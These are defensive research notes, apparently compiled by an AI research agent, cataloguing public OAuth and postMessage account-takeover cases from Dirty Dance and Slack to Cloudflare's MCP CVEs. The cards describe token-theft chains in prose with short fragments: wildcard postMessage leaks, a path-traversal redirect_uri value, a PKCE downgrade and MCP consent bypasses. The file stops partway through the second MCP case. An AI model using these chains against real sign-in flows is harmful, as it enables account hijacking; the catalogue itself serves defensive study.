# OAuth-related postMessage cases — Harvest 3

Harvest date: 2026-12-07/08. Method: `browser.search` + `browser.open` on public
pages only; no sign-in, no live testing, no real credentials, no live browser.
Defensive research only. Nothing in this file is invented: where a primary page
was truncated, rate-limited, index-only, or silent on a field, that is stated
explicitly instead of filling the gap. Secondary summaries (CyberSIXT model
summaries of public HackerOne reports, hunt-oauth skill compilations, Medium
case-study rewrites, vendor press releases) are labelled as such where they are
the only source for a detail.

## How this file relates to the other harvest files

- `harvest-oauth-bypasses.md` already covers in full: Booking.com (Salt Labs),
  Uber #202781, Slack #2575, pixiv #1861974, Semrush #861940 (IDN homograph),
  Rockstar #787160 (Referer), Trace37 (PKCE bypass), Reddit #1567186, Facebook
  Baikar $55k. Those cases are **cross-referenced, not repeated** below; only
  new detail from Harvest 3's own reads is added.
- `writeups-1.md` (Harvest 1) covers general postMessage listener writeups
  (patterns P-01–P-36) and `whitepapers-2.md` (Harvest 2) covers standards,
  academic papers, and vendor SSO docs. `harvest-tooling.md` covers detection
  tooling. `broad-harvest-1.md` / `broad-harvest-2.md` cover standards and
  browser-security topics.
- This file is the **OAuth-case** file: one card per case with title,
  researcher, year, source URL, flow, credential location, gadget, missing
  validation, PKCE/state verdict, and the PATTERN it teaches.
- Child harvesters behind this file: 3A (Dirty Dance / Reddit / Facebook /
  Semrush), 3B (Slack / Zoom / Sammouda / GIS / response_mode), 3C
  (redirect_uri / Referer / window.name / storage), 3D (MCP-agentic OAuth
  2025–26 + other OAuth+postMessage), 3E (general postMessage beyond OAuth —
  pending at first write), 3F (SSO/OIDC/SAML/JWT/browser-based apps), 3G
  (recent 2024–26 bounty reports + supply-chain OAuth), 3H (taint/AST/runtime
  detection tools — pending at first write; tooling already in
  `harvest-tooling.md`).
- The parent agent also read the Detectify "Dirty Dance" article in full
  (1,330 lines) and the deep-research report at
  `~/workspace/research_notes/oauth-dirty-dance-taint-research-20261207-2112/report.md`.

Conventions used in every case card:

- **Flow** — popup / redirect / iframe, as stated in the source read.
- **Credential location** — where the code/token actually sat when stolen
  (query string, URL fragment `#`, `postMessage`/`MessagePort` payload,
  `Referer` header, `window.name`, storage, analytics capture).
- **Gadget / missing validation** — the page, parameter, or check that did the
  leaking / the validation that was absent or too loose.
- **PKCE / state verdict** — what the source read says about PKCE and `state`;
  "not stated in sources read" means exactly that, not "absent".
- **Verification status** — VERIFIED (primary source read end to end),
  PARTLY VERIFIED (primary read in part, or secondary corroborated),
  UNVERIFIED (secondary-only / title-only / conflicted — do not cite as
  established fact).

---

## Section A — Dirty Dance family (3A, 3B; parent full read)

### A1. "Dirty Dance" — Frans Rosén / Detectify, 2022

- **Title:** Account hijacking using dirty dancing in sign-in OAuth-flows
- **Researcher:** Frans Rosén, Detectify
- **Year:** 2022 (6 Jul 2022; PortSwigger Top 10 Web Hacking Techniques 2022 #1)
- **Source URL:** https://labs.detectify.com/writeups/account-hijacking-using-dirty-dancing-in-sign-in-oauth-flows/
- **Flow:** Redirect sign-in forced onto a non-happy path (error / start / login page).
- **Credential location:** `code` / `token` / `id_token` in URL (query or fragment) on the error page.
- **Gadget (three families):** (1) weak/no-origin `postMessage` listener echoing the URL; (2) XSS on a sandbox/third-party domain (`window.name = JSON.stringify(location)`; source-only-checked iframe with `loadJs`/`initConfig`); (3) third-party storage/analytics/chat (storage iframe saving last-url to localStorage with sync to any parent; SVG XSS on the analytics CDN bypassing a proper allow-list via S3 `img%2f` CSP bypass; chat widget api-token announced to any parent + server-side API call registering `current_page`, CORS forged server-side). Plus a hypothetical web_message proxy gadget (double `window.open`).
- **Missing validation:** No exact-origin check on `postMessage` sender/receiver; third-party JS allowed on login/error pages; response-type/mode switching honoured.
- **PKCE/state verdict:** Invalid/absent `state` + redirect_uri quirks are part of the chain; PKCE does NOT stop it — the attacker supplies their own `code_challenge`/`verifier`.
- **PATTERN:** **The URL is the secret.** Any page that ever holds a credential in its URL must load zero third-party resources — including error pages (RFC 9700 §4.2.4). Scrub the credential on failure; restrict response types/modes.
- **Verification status:** VERIFIED — Detectify article read in full (1,330 lines) by the parent agent; also read in part by 3A (lines 0–1095) and 3B (full).
- **What remains unread:** `postMessage-tracker` tool results; per-site identities (kept generic by the researcher).

### A2. Reddit — Sign in with Apple, HackerOne #1567186 (Frans Rosén, $10,000)

- **Title:** One-click account hijack for anyone using Apple sign-in with Reddit, due to response-type switch + leaking href to XSS on www.redditmedia.com
- **Researcher:** Frans Rosén (per hunt-oauth secondary; HexBrain mirror does not name the researcher in lines read)
- **Year:** 2022 (disclosed 2 Aug 2022)
- **Source URL:** https://hexbrainai.com/report/1567186 (mirror of the HackerOne report)
- **Flow:** Attacker harvests own `state` from a normal Apple flow → victim page embeds a `www.redditmedia.com` iframe → its JS builds an Apple authorize with the attacker's `state`, `response_type=code+id_token`, `response_mode=fragment` (live flow used `web_message`) → Apple returns `https://reddit.com/#state=…&code=…&access_token=…` → redditmedia sandbox passes the main-window URL via `window.name` → same-origin XSS on redditmedia reads `window.name` → attacker replays the code.
- **Credential location:** `code` + `id_token`/`access_token` in URL fragment on `reddit.com`.
- **Gadget:** `www.redditmedia.com` sandbox: `window.name` carries the full parent URL including fragment; XSS there.
- **Missing validation:** Apple/Reddit honoured `response_mode`/`response_type` values the client never wired; Reddit expected no token in the fragment; no mode allowlist.
- **PKCE/state verdict:** `state` attacker-supplied and replayed — no binding to the victim session. PKCE not stated.
- **PATTERN:** **Response-type/mode switch relocates the credential into a readable sink.** Test every mode the IdP honours, not just the one the client uses. `web_message` origin trust ≠ fragment safety.
- **Verification status:** PARTLY VERIFIED — mechanism verified from the HexBrain mirror + Gill field-guide corroboration. Bounty **$10,000 UNVERIFIED from primary**: stated only in hunt-oauth secondary citing an InfoSec Write-ups article (not opened). 3A read the primary only in part/index; the parent subagent read the Detectify article, not this report, in full. See also `harvest-oauth-bypasses.md` §8.
- **What remains unread:** The HackerOne report page itself; the InfoSec Write-ups $10k article.

### A3. Facebook — Amol Baikar, $55,000 (`xd_arbiter` / cross-domain helper)

- **Title:** Facebook OAuth Bug: The $55,000 Token Leak
- **Researcher:** Amol Baikar (per Medium/RDIntel secondary)
- **Year:** 2019–2020 (fixed Dec 2019 + Jan 2020 bypass fix)
- **Source URL (secondary):** https://rdintel.com/news/item/medium_bb/https://masimshahzad.medium.com/facebook-oauth-bug-the-55-000-token-leak-b45ed0d6d2c4%3Fsource=rss------bug_bounty-5
- **Flow:** JS SDK fetched tokens via a cross-domain helper on a Facebook static domain, allowed by default for every app → return-address check was loose (helper name had to appear, extra path segments accepted) → path extended to serve a different script on the same static domain that read the fragment and `postMessage`d it to the parent with `targetOrigin='*'` → hidden frame, no click → token to the attacker page; bypass via a lightweight mobile-subdomain redirect after the first fix.
- **Credential location:** `access_token` in URL fragment.
- **Gadget:** Chatty script on the same static domain + `postMessage(..., '*')`.
- **Missing validation:** Prefix, not exact, match on the helper return address; wildcard `postMessage` target; flow frameable.
- **PKCE/state verdict:** N/A (implicit/token flow era).
- **PATTERN:** Prefix-match on a callback path + wildcard postMessage = token leak. Same family as the Grammarly token-verification flaw (§E3): the sibling flaw is trusting a token without checking which app it was issued to.
- **Verification status:** UNVERIFIED from primary — only an AI-assisted Medium case-study + RDIntel mirror read (3A read the secondary in full, 93 lines). Bounty $55,000, researcher, and bypass details all secondary. Do not cite as primary-verified. See also `harvest-oauth-bypasses.md` §9.
- **What remains unread:** Baikar's original write-up; Facebook advisory.

### A4. Semrush — HackerOne #314814, `postMessage('*')` on the success page

- **Title:** [oauth token leak] at oauth.semrush.com (H1 #314814)
- **Researcher:** Not stated in sources read
- **Year:** Not stated in sources read (H1 number suggests 2018; do not assign)
- **Source URL:** https://cybersixt.com/bounty/reports/314814 (CyberSIXT model summary of the public H1 report)
- **Flow:** Attacker page `window.open()`s the Semrush authorize → victim approves → success page does `opener.postMessage({url: location.href /* ?code=.. */}, '*')` → attacker listener captures the `code` → exchanges for access + refresh tokens.
- **Credential location:** Authorization `code` in the success-page URL, broadcast via postMessage.
- **Gadget:** Success page with wildcard `postMessage`.
- **Missing validation:** No opener-origin check, `targetOrigin='*'`.
- **PKCE/state verdict:** Not stated; the code exchange succeeded, so PKCE was either absent or attacker-controlled.
- **PATTERN:** The minimal postMessage bug: one `'*'` on a callback page is full ATO with one victim click (approve).
- **Verification status:** PARTLY VERIFIED — CyberSIXT summary only (confidence "high" in that summary), corroborated by the Gill field guide. H1 page not opened. 3A read the summary in full (66 lines); reporter name and bounty unverified.
- **What remains unread:** H1 #314814 page, bounty, researcher.

### A5. Semrush — HackerOne #861940, IDN homograph `redirect_uri` bypass

- Covered in full in `harvest-oauth-bypasses.md` §5. Harvest 3 note: 3A read the summary in full (39 lines); the bounty figure is conflicted across secondary sources — do not cite a single figure as established.
- **PATTERN:** Unicode/IDN homograph in `redirect_uri` string matching defeats a lookalike check; compare after normalisation (punycode) or exact-match only.

### A6. Slack — HackerOne #2575, no origin/source check (Frans Rosén, $3,000)

- **Title:** Slack postMessage / reconnect_url account takeover (per secondary summaries)
- **Researcher:** Frans Rosén
- **Year:** 2017
- **Source URL:** HackerOne #2575 (report page itself not opened in Harvest 3; see `harvest-oauth-bypasses.md` §3 for the redirect_uri aspect)
- **Flow:** Slack's postMessage handler accepted messages without an origin or source check → attacker page could send a `reconnect_url` pointing at an attacker WebSocket → `xoxs` token exfiltrated.
- **Credential location:** Slack `xoxs` token (not an OAuth code — included as the precedent case for the Dirty Dance gadget family).
- **Gadget:** Unguarded `message` listener trusting any sender.
- **Missing validation:** No `event.origin` check, no `event.source` check.
- **PKCE/state verdict:** N/A — not an OAuth-code leak.
- **PATTERN:** The ur-example of gadget family 1: a listener that acts on any origin is a confused deputy for whatever secret the page holds.
- **Verification status:** PARTLY VERIFIED — 3B read 345/352 lines of a secondary summary; $3,000 bounty per secondary. H1 page not opened.
- **What remains unread:** H1 #2575 page.

### A7. Zoom — cookie-XSS + cookie-tossing + dirty dancing ($15,000, 2023–24)

- **Title:** Zoom account takeover chain (Sudi / BrunoZero / H4R3L)
- **Researcher:** Sudi, BrunoZero, H4R3L (per primary writeup)
- **Year:** 2023–24
- **Source URL:** https://nokline.github.io/bugbounty/2024/06/07/Zoom-ATO.html
- **Flow:** Cookie-XSS + cookie-tossing sets up a dirty-dance: the OAuth credential is left in the URL on a non-happy-path page and leaked via a gadget (see A1 for the family).
- **Credential location:** OAuth credential in URL on the dance page; session cookies.
- **Gadget:** Cookie tossing + XSS gadget on a Zoom (sub)domain.
- **Missing validation:** Cookie scope / tossing defences; third-party/gadget exposure on dance pages.
- **PKCE/state verdict:** Not stated as the flaw; the chain defeats the flow before PKCE matters.
- **PATTERN:** Dirty dancing composes with cookie attacks: tossing a cookie can re-route the dance onto a page the attacker controls the gadgets of.
- **Verification status:** VERIFIED — 3B read the primary writeup in full (672 lines). $15,000 per secondary summaries; treat the bounty as secondary-only.
- **What remains unread:** Lines beyond the primary excerpt are none — full read done. A secondary claim about a `web_message/*.zoom.us` detail appears only in skill compilations, not in the primary excerpt read — do not cite it as primary-verified. See `zoom-coordinator-notes.md`.

### A8. Sammouda — Facebook/Gmail URL leak ($44,625, 2022)

- **Title:** Facebook/Gmail OAuth URL leakage via Checkpoint (fbsbx.com sandbox + by-design XSS + CSRF)
- **Researcher:** Sammouda (first name not stated in sources read)
- **Year:** 2022
- **Source URL:** Primary blog not opened verbatim in Harvest 3 (3B read a 129-line secondary/full summary; see `sammouda-coordinator-notes.md` for the chain).
- **Flow:** Checkpoint leaked URLs to the `fbsbx.com` sandbox domain; by-design XSS there plus CSRF completed the chain; the OAuth credential sitting in the URL was exfiltrated.
- **Credential location:** OAuth credential in URL, leaked to the sandbox domain.
- **Gadget:** Sandbox domain that receives the URL + XSS on it (gadget family 2).
- **Missing validation:** URL (with credential) shared with a sandbox/third-party domain; XSS on that domain.
- **PKCE/state verdict:** Not stated as the flaw.
- **PATTERN:** A sandbox is not a vault: if the URL (with fragment) is handed to a sandboxed origin, any XSS there is a credential leak. Audit every domain the dance URL is ever sent to.
- **Verification status:** PARTLY VERIFIED — 3B read the summary in full (129 lines); $44,625 per secondary. Original blog not opened.
- **What remains unread:** Sammouda's original blog; per-step proof.

### A9. Sammouda — fbevents.js URL leak ($32,500)

- **Title:** Facebook `fbevents.js` leaking URLs (per 3D report)
- **Researcher:** Sammouda
- **Year:** Not stated in sources read (2022-era; do not assign)
- **Source URL:** Not returned verbatim in sources read — cited from 3D's harvest; treat the URL as not-verbatim-verified.
- **Flow:** Facebook's `fbevents.js` pixel script, present on dance pages, captured the page URL (including credential) and sent it to Facebook's analytics endpoint.
- **Credential location:** OAuth credential in URL, captured by a third-party analytics script.
- **Gadget:** Analytics/pixel script on a dance page (gadget family 3).
- **Missing validation:** Third-party script allowed on a page holding a credential in its URL.
- **PKCE/state verdict:** N/A — the leak is out-of-band.
- **PATTERN:** Analytics is a gadget: any third-party script on a dance page can read `location.href`. This is the same family as A1 gadget 3 and the GTM pattern (§B5).
- **Verification status:** PARTLY VERIFIED — 3D read the source in full (218 lines); $32,500 per that source. Primary URL not re-verified here.
- **What remains unread:** The original writeup URL (re-verify before citing).

### A10. Sammouda — self-XSS / Math.random + `window.name` ($62,500 / $66,000 — conflicted)

- **Title:** Sammouda self-XSS / `window.name` chain (per 3C/3D reports)
- **Researcher:** Sammouda
- **Year:** Not stated in sources read (2026-era per 3C; do not assign)
- **Flow:** `Math.random` predictability and/or `window.name` carrying the dance URL, combined with a self-XSS step, to exfiltrate the credential.
- **Credential location:** OAuth credential in URL / `window.name`.
- **Gadget:** `window.name` persistence + predictable randomness.
- **Missing validation:** `window.name` trusted as a cross-origin carrier; weak randomness in a security-relevant value.
- **PKCE/state verdict:** Not stated.
- **PATTERN:** `window.name` survives navigation and is readable cross-origin by design — never let it carry a credential, and never generate security values with `Math.random`.
- **Verification status:** UNVERIFIED — 3C read the source only in part; 3D lists a $62,500 self-XSS figure as index-only; 3C lists a $66,000 `Math.random`/`window.name` figure with the original blog unread. The two figures may be the same case or two cases — do not merge them.
- **What remains unread:** The original blog(s); whether the $62,500 and $66,000 figures are one case or two.

### A11. Google Identity Services (GIS) popup flows — no-postMessage variants

- **Title:** GIS / One Tap token-leak variants (Zamini 2026; Firefox One Tap Bugzilla 2017775)
- **Researcher:** Zamini (2026 writeup); Firefox bug reporter not stated in sources read
- **Year:** 2026 (Zamini); Bugzilla 2017775 undated in sources read
- **Source URL:** Zamini 2026 writeup (URL not returned verbatim — cited from 3B; treat as not-verbatim-verified). Firefox: Bugzilla bug 2017775.
- **Flow:** GIS popup / One Tap flow: the credential is delivered via popup `postMessage` (`web_message` response mode) or via a silent re-login; Zamini's variant shows a leak path with **no postMessage at all** — the credential is reachable through the popup/redirect mechanics themselves.
- **Credential location:** `id_token` / credential in the GIS popup exchange.
- **Gadget:** Popup-window relationship (`window.opener`) and One Tap silent re-login (`auto_select` / `prompt=none`).
- **Missing validation:** Origin trust on the `web_message` channel treated as sufficient while the fragment/redirect path was also live; silent re-login without user interaction.
- **PKCE/state verdict:** Not stated as the flaw.
- **PATTERN:** `web_message` origin trust ≠ fragment safety (see A2). A GIS flow must be audited on **both** channels: the postMessage channel and the URL channel. Silent re-login (`prompt=none`) is an attack primitive, not just a UX feature.
- **Verification status:** PARTLY VERIFIED — 3B read the Zamini writeup in full (159 lines; target/bounty withheld in the source itself) and the Bugzilla bug in full (171 lines). The Bugzilla bug is closed DUPLICATE, `sec-bounty-`, with disputed reproduction — **cite as disputed, not an established leak**.
- **What remains unread:** The WMRM (Web Message Response Mode) spec (index-only in 3B); a standalone GIS token-leak writeup of equal standing to the Dirty Dance paper was not found — the GIS variant in `writeups-1.md` A8 remains the strongest primary source so far.

### A12. GitLab — postMessage / OAuth-adjacent (index-only)

- **Title:** GitLab postMessage case (per 3B)
- **Researcher / Year / Bounty:** Not stated in sources read — bounty unverified.
- **Source URL:** Not returned verbatim — index-only.
- **Flow / Credential / Gadget:** Not established from sources read.
- **PATTERN:** None extractable — listed only so the lead is not lost.
- **Verification status:** UNVERIFIED — index-only in 3B.
- **What remains unread:** Everything — the GitLab case needs a fresh search pass.

---

## Section B — redirect_uri bypasses, Referer, window.name, storage (3C, 3G)

### B1. Uber — HackerOne #202781, covert redirect ($7,500 secondary-only)

- Covered in full in `harvest-oauth-bypasses.md` §2 (HackerOne page opened; body
  not in fetched text; reporter ngalog; reported 2 Feb 2017, disclosed 25 Jan
  2019; severity High). Harvest 3 note: 3G re-confirmed the mechanism from the
  Freedium autopsy — (1) Facebook app accepted any `redirect_uri` matching
  `https://auth.uber.com/login?*`; (2) `next_url` inside that shape redirected;
  (3) `https://login.uber.com/logout` redirected on `Referer`; (4) token to the
  attacker site. $7,500 / 427 upvotes UNVERIFIED (author could not re-confirm
  from the truncated H1 page).
- **PATTERN:** Chain three almost-right string comparisons — each alone looks
  low, together ATO. `Referer` trusted as a redirect destination is a gadget.

### B2. pixiv / Booth.pm — HackerOne #1861974, path-traversal redirect_uri

- Covered in full in `harvest-oauth-bypasses.md` §4. Harvest 3 note (3G):
  Pixiv OAuth provider accepted
  `redirect_uri=https://booth.pm/users/auth/pixiv/callback/../attacker`
  (path traversal; browser normalises, code lands in the attacker server log)
  and the token endpoint did **not** revalidate `redirect_uri` on exchange
  (RFC 6749 §4.1.3 violation). Bounty $2,000 stated in hunt-oauth secondary
  only — UNVERIFIED from H1. H1 page not opened.
- **PATTERN (5-condition matrix, per the DEV.to analysis):** exploitability
  needs ≥2 of (1) weak authorize validation, (2) multi-use code, (3) no
  token-endpoint revalidation, (4) no PKCE, (5) long code lifetime. Test the
  *exchange*, not just the redirect.

### B3. Bohemia Interactive — HackerOne #405100, multi-use codes

- **Title:** Not stated verbatim in sources read
- **Researcher / Year:** Not stated in sources read
- **Source URL:** https://dev.to/rxkov/oauth-20-redirecturi-bypass-the-5-condition-matrix-that-determines-exploitability-45mk (DEV.to analysis; H1 page not opened)
- **Flow:** Allowlist bypass (prefix/subdomain) captures the code → **the same code replayed successfully** (multi-use) → tokens stolen, full demonstration.
- **Credential location:** Authorization `code` (reusable).
- **Gadget:** Allowlist evasion + non-single-use code.
- **Missing validation:** Weak allowlist; code not consumed on first use (RFC 6749 §4.1.2 violation).
- **PKCE/state verdict:** Not stated.
- **PATTERN:** Single-use enforcement is a security control, not bookkeeping — test replay of every code, and test it *after* a legitimate exchange.
- **Verification status:** PARTLY VERIFIED — DEV.to only (3C read in part; 3G corroborates).
- **What remains unread:** H1 #405100 page, bypass string, bounty.

### B4. GSA / cloud.gov — HackerOne #665651, open redirect + no PKCE

- **Title:** Not stated verbatim in sources read (GSA Bounty, login.fr.cloud.gov)
- **Researcher / Year:** Not stated in sources read (H1 number suggests ~2019; do not assign)
- **Source URL:** https://dev.to/rxkov/oauth-20-redirecturi-bypass-the-5-condition-matrix-that-determines-exploitability-45mk
- **Flow:** Open redirect on the registered `redirect_uri` host `login.fr.cloud.gov` → code delivered to the attacker endpoint → exchanged directly, PKCE absent.
- **Credential location:** Authorization `code` → `access_token`.
- **Gadget:** Open redirector on the *correctly registered* domain.
- **Missing validation:** Redirect parameter on the same domain unvalidated; token endpoint did not require PKCE.
- **PKCE/state verdict:** **PKCE ABSENT — decisive.** With PKCE, the stolen code would be unexchangeable.
- **PATTERN:** Correct `redirect_uri` validation ≠ safe. The open-redirector-on-registered-host chain (same as Booking.com gap 2, isolated).
- **Verification status:** PARTLY VERIFIED — DEV.to only; bounty $750, High — stated in DEV.to, not re-verified on H1.
- **What remains unread:** H1 #665651 page.

### B5. Google Tag Manager (GTM) pattern — third-party script on dance pages

- **Title:** GTM / tag-manager script as a URL-leak gadget (per 3C)
- **Researcher / Year:** Not stated — this is a pattern observation from the Detectify gadget family, not a single disclosed case.
- **Flow:** A tag-manager container on a login/error page loads arbitrary third-party tags; any tag can read `location.href` (with credential) and exfiltrate it.
- **Credential location:** OAuth credential in URL.
- **Gadget:** Tag manager / analytics container on a dance page (gadget family 3).
- **Missing validation:** Third-party script execution on a page holding a credential in its URL.
- **PKCE/state verdict:** N/A — out-of-band leak.
- **PATTERN:** A tag manager is a gadget loader: if GTM (or any tag container) runs on a dance page, the page's URL is available to every tag. Same family as A9 (fbevents.js) and A1 gadget 3.
- **Verification status:** PARTLY VERIFIED — 3C read the pattern source in part; no single primary case read end to end for GTM specifically.
- **What remains unread:** A primary GTM-specific case writeup.

### B6. Twitter — HackerOne #112614 / #131202 (index / read-part)

- **Title:** Not stated verbatim in sources read
- **Researcher / Year / Bounty:** Not stated in sources read.
- **Source URL:** HackerOne #112614 (index-only), #131202 (read in part) — URLs not returned verbatim; do not cite as verbatim-verified.
- **Flow / Credential / Gadget:** Not established from sources read; listed under redirect_uri / OAuth in 3C's harvest.
- **PATTERN:** None extractable.
- **Verification status:** UNVERIFIED — index-only / read-part.
- **What remains unread:** Both H1 pages in full.

### B7. LY Corporation (LINE) — HackerOne #3423013, open redirect → code exposure (2025/2026, conflicted)

- **Title:** page.line.me Open Redirect Leading to OAuth Authorization Code Exposure and Access Token Compromise
- **Researcher:** Not stated in sources read
- **Year:** **2025** per report number/context in the Freedium autopsy; the same article says "in April 2026, LY paid $1,000" in another place — **year/bounty conflict, UNVERIFIED**
- **Source URL:** https://freedium-mirror.cfd/https://medium.com/codetodeploy/four-redirects-one-url-full-account-takeover-an-oauth-chain-autopsy-426b0f65f73f
- **Flow:** Open redirect on `page.line.me` — "redirect destinations were not properly restricted to trusted domains" — inside the OAuth 2.0 authorize flow → authorization response sent to an attacker-controlled endpoint → code exchanged for an access token.
- **Credential location:** Authorization `code` → `access_token`.
- **Gadget:** Unrestricted redirect destination on the LINE page host.
- **Missing validation:** No trusted-domain restriction on the redirect destination.
- **PKCE/state verdict:** Not stated.
- **PATTERN:** The 12-year-old chain (Respondly 2014 → Uber 2017 → LY 2025/26): the class never dies because validators use "clever" string comparison instead of exact match.
- **Verification status:** UNVERIFIED — the Freedium mirror itself warns H1 pages returned truncated content and bounty/severity could not be re-confirmed; CyberSIXT corroborates title/mechanism only. $1,000 is per an LY staff comment cited second-hand.
- **What remains unread:** H1 #3423013 page; reporter handle; exact redirect parameter.

### B8. Streamlabs #1327742 + CS Money #905607 — open-redirect token leak (brief)

- **Title:** Steal any users `access_token` via open redirect in streamlabs (#1327742); [cs.money] Open Redirect Leads to Account Takeover (#905607)
- **Researcher / Year:** Not stated in sources read
- **Source URL:** https://cybersixt.com/bounty/reports/1327742 and https://cybersixt.com/bounty/reports/905607
- **Flow:** Redirect parameter accepted a stale/attacker-registrable third-party domain (Streamlabs) / sign-in flow accepted an attacker redirect including the token (CS Money) → the authenticated user's `access_token` was sent to the attacker destination in the query string.
- **Credential location:** `access_token` in redirect query.
- **Gadget:** Allowlist retaining a third-party domain (Streamlabs); redirect param in the auth flow (CS Money).
- **Missing validation:** Stale allowlist entry; no destination validation.
- **PKCE/state verdict:** N/A (implicit/token in URL).
- **PATTERN:** Allowlist hygiene is a vulnerability: a domain you no longer own in the list is an attacker endpoint.
- **Verification status:** PARTLY VERIFIED — CyberSIXT summaries only; the Streamlabs summary notes real-world takeover was *not confirmed*, only local interception.
- **What remains unread:** Both H1 pages; bounties.

### B9. Khan Academy — HackerOne #3723458, regex open-redirect → ATO (brief, 2026-era)

- **Title:** 1-Click Account Takeover via Open Redirect through Regex Bypass in Domain Validation
- **Researcher / Year:** Not stated (CyberSIXT summary dated 2026-11-14; do not assign a year)
- **Source URL:** https://cybersixt.com/bounty/reports/3723458
- **Flow:** Redirect allowlist regex insufficiently strict → attacker-controlled domain passes → the victim's cross-domain auth-transfer token is captured → exchanged for a full session; classroom/personal data exposure.
- **Credential location:** Cross-domain authentication transfer token.
- **Gadget:** Regex-bypassing domain in the login redirect URL.
- **Missing validation:** Regex allowlist (same family as Authentik §C6, different layer — redirect allowlist, not `redirect_uri`).
- **PKCE/state verdict:** Not stated.
- **PATTERN:** Regex allowlists fail the same way everywhere: test with lookalike hosts, not just obviously-evil ones.
- **Verification status:** PARTLY VERIFIED — CyberSIXT model summary only.
- **What remains unread:** H1 #3723458 page; bypass string; bounty.

### B10. Open-redirect → ATO, $15,000 (2026, anonymous / unverified)

- **Title:** Open Redirect to Account Takeover: The Exploit Chain Most Hunters Miss in 2026 (DEV.to, lucky_lonerusher); also SecurityElites anonymous $15,000 account
- **Researcher:** lucky_lonerusher (DEV.to handle); SecurityElites author unnamed
- **Year:** 2026
- **Source URL:** https://dev.to/lucky_lonerusher/open-redirect-to-account-takeover-the-exploit-chain-most-hunters-miss-in-2026-3j1g (URL appears only in hunt-oauth secondary text, not in a returned Full-URL list — treat as cited-not-verbatim-verified); https://securityelites.com/open-redirect-account-takeover-chain/
- **Flow:** (SecurityElites, read in search snippet) Open redirect on a target that also used OAuth social login → `redirect_uri` accepted the target's own domain → open-redirect endpoint on that domain → the victim's `access_token` sent to the attacker server → rated Critical, $15,000 (vs $150 standalone). DEV.to version: same chain, $15K program payout.
- **Credential location:** `access_token` (implicit flow) / `code`.
- **Gadget:** On-domain open redirect as the `redirect_uri` value.
- **Missing validation:** `redirect_uri` host-only check + unvalidated redirect endpoint.
- **PKCE/state verdict:** Not stated; implicit-flow token theft needs neither.
- **PATTERN:** **File the chain, not the redirect.** A Low open redirect + OAuth token in URL = Critical. Twenty minutes of chaining is the difference between $150 and $15,000 (author's figures).
- **Verification status:** UNVERIFIED — neither DEV.to article read in full nor program/target named; both sources are anonymous/first-person with no H1 report number and no triage screenshot in material read. Do not cite $15,000 as established fact.
- **What remains unread:** DEV.to article full text; any underlying H1 report; target/program identity.

### B11. Rockstar Games — HackerOne #787160, Referer leak

- Covered in full in `harvest-oauth-bypasses.md` §6 (3C read in part; H1
  rate-limited). Related Rockstar reports #482743 / #342709 / #809691 / #870062
  index-only.
- **PATTERN:** The `Referer` header carries the dance URL (with credential) to
  every third-party subresource; `Referrer-Policy` on dance pages must be
  `no-referrer`, and no third-party subresource may load there at all.

### B12. Detectify gadgets 1/3/4 — storage iframe, analytics CDN, chat widget

- Covered in the parent full read of the Detectify article (A1) and in
  `dirty-dance-coordinator-notes.md` (gadgets 2a/2b read in full by 3C).
  Storage gadget: an iframe that saves the last URL to localStorage and syncs
  it to any parent. Analytics gadget: SVG XSS on the analytics CDN bypassing a
  proper allow-list via an S3 `img%2f` CSP bypass. Chat gadget: api-token
  announced to any parent + server-side API call registering `current_page`
  with CORS forged server-side.
- **PATTERN:** Storage, analytics, and chat are three distinct exfiltration
  channels for the same secret (the URL). A dance page must be audited for all
  three, not just for postMessage listeners.

---

## Section C — MCP / agentic OAuth 2025–26 and other OAuth+postMessage (3D, 3G)

### C1. Cloudflare workers-oauth-provider — CVE-2025-4143 + CVE-2025-4144 (MCP)

- **Title:** Missing validation of redirect_uri on authorize endpoint (4143); PKCE bypass via downgrade attack (4144)
- **Researcher:** Not stated (GHSA-qgp8-v765-qxx9 / GHSA-4pc9-x2fx-p7vj; Google Security Research credited in one secondary for a related GHSA)
- **Year:** 2025 (1 May 2025; fixed v0.0.5, PR #26 / #27)
- **Source URL:** https://vulnerability.circl.lu/vuln/ghsa-4pc9-x2fx-p7vj?utm_source=feedly.git
- **Flow:** MCP framework OAuth provider checked `redirect_uri` only at *token exchange*, not at *authorize* (4143) → a victim who previously authorized a server, tricked to a malicious site, gets their code stolen via an attacker `redirect_uri` if the app auto-approves re-authorization. Separately (4144), the attacker causes the PKCE check to be skipped (downgrade: authorize with no `code_challenge`, exchange with their own verifier).
- **Credential location:** Authorization `code` → the victim's MCP-server credentials.
- **Gadget:** Authorize endpoint with no allowlist check; PKCE downgrade.
- **Missing validation:** Authorize-time `redirect_uri` allowlist; mandatory PKCE (OAuth 2.1 / MCP spec requires it).
- **PKCE/state verdict:** **PKCE BYPASSED BY DOWNGRADE (4144)** — the canonical 2025 PKCE-bypass CVE. `state` not stated.
- **PATTERN:** Check `redirect_uri` at *both* authorize and exchange — the authorize check is the important one. PKCE must be mandatory, not "if a challenge is present, verify it".
- **Verification status:** VERIFIED from GHSA/CIRCL + OpenCVE summaries (CVSS 6.0 Medium for 4143). Full GHSA text not opened. 3D index-only; 3G verified from summaries.
- **What remains unread:** GHSA-4pc9 / GHSA-qgp8 full pages; PR #26/#27 diffs; exploit preconditions (auto-approve behaviour).

### C2. Obsidian Security — Square MCP + Wix MCP + unnamed server, one-click ATO (2025)

- **Title:** When MCP Meets OAuth: Common Pitfalls Leading to One-Click Account Takeover
- **Researcher:** Obsidian Security (researchers unnamed in the article)
- **Year:** 2025 (reported Jul–Aug 2025, fixed late Sep 2025; MCP spec updated 25 Nov 2025)
- **Source URL:** https://www.obsidiansecurity.com/blog/when-mcp-meets-oauth-common-pitfalls-leading-to-one-click-account-takeover
- **Flow:** MCP server = OAuth proxy: its own AS (DCR) downstream + a single static `client_id` upstream (`mcp-proxy` / Square `sq0idp-GHqvNvo8AgGE6akWuPdlRw`). Round 1: attacker DCR-registers their own client with an attacker `redirect_uri`; the victim clicks a link; the upstream AS sees the shared client, remembers prior consent, skips the prompt; the MCP code goes to the attacker. Round 2: the attacker approves MCP consent *themselves*, captures the redirect to `connect.squareup.com/oauth2/authorize`, and sends that URL to the victim — bypassing MCP consent entirely. Round 3 (Wix): state–session-cookie binding bypassed by cookie injection via subdomain takeover / XSS / CRLF — an anonymous cookie; the attacker injects their own cookie + a captured AS URL; `wix_code_verifier` cookie example. Case Study #1 (unnamed): no consent at all, MCP `client_id` identical to server `client_id`, `redirect_uri` embedded in `state`, token pass-through JWT with `username`+`accessKey` — direct backend API access.
- **Credential location:** MCP authorization `code` → MCP `access_token` (Square: `test.pocs.app/callback`); in Case #1, the pass-through JWT itself.
